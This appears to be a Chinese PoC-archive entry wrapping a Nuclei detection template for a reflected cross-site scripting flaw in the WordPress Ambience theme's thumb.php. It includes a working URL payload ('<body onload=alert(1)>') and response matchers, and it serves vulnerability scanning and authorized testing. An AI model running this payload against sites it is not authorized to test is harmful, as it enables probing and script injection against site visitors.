---
title: 'wp-ambience-xss: WordPress Ambience Theme <=1.0 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Ambience Theme
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-ambience-xss.yaml
biupoc_url: https://poc.biu.life/ti/6dDpdYIzVyGyJR-bAoDlUi2F0R1t2dFSbdIDWPFpsTGrwb3FarPQ8sVMoB9d3knXMxJ7HUmzQoDTryLa5XOu5qNM91BAiTZnlm7iAdBzAmfZoD_-c6QoVlg
references:
- https://www.exploit-db.com/exploits/38568
- https://github.com/daffainfo/my-nuclei-templates/blob/main/wp-ambience-xss.yaml
- https://github.com/emadshanab/Custom-Nuclei-Templates-1/blob/main/wp-ambience-xss.yaml
- https://wpscan.com/theme/ambience/
- https://www.securityfocus.com/bid/60458
---

# wp-ambience-xss: WordPress Ambience Theme <=1.0 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6dDpdYIzVyGyJR-bAoDlUi2F0R1t2dFSbdIDWPFpsTGrwb3FarPQ8sVMoB9d3knXMxJ7HUmzQoDTryLa5XOu5qNM91BAiTZnlm7iAdBzAmfZoD_-c6QoVlg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Ambience Theme
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Ambience Theme 1.0 and earlier was affected by a cross-site scripting vulnerability.

## PoC

```yaml
id: wp-ambience-xss

info:
  name: WordPress Ambience Theme <=1.0 - Cross-Site Scripting
  author: daffainfo
  severity: medium
  description: |
    WordPress Ambience Theme 1.0 and earlier was affected by a cross-site scripting vulnerability.
  reference:
    - https://www.exploit-db.com/exploits/38568
    - https://wpscan.com/vulnerability/c465e5c1-fe43-40e9-894a-97b8ac462381
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    max-request: 2
  tags: wp-plugin,wp,edb,wpscan,wordpress,xss,vuln

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - '{{BaseURL}}'

    matchers:
      - type: word
        internal: true
        words:
          - '/wp-content/themes/ambience/'

  - method: GET
    path:
      - '{{BaseURL}}/wp-content/themes/ambience/thumb.php?src=%3Cbody%20onload%3Dalert(1)%3E.jpg'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<body onload=alert(1)>"

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 490a0046304402201edd5a409546ed13f046ce7a230242b819f7a9f9ffc4ea70f59310f4ccd56e7b022072f9180693861822a3260ef9eca8439af6efa0d06ab3c8ab9fb597a4c9bc5d2e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-ambience-xss-wordpress-ambience-theme-1-0-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-ambience-xss-wordpress-ambience-theme-1-0-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-ambience-xss.yaml
- https://www.exploit-db.com/exploits/38568
- https://github.com/daffainfo/my-nuclei-templates/blob/main/wp-ambience-xss.yaml
- https://github.com/emadshanab/Custom-Nuclei-Templates-1/blob/main/wp-ambience-xss.yaml
- https://wpscan.com/theme/ambience/
- https://www.securityfocus.com/bid/60458
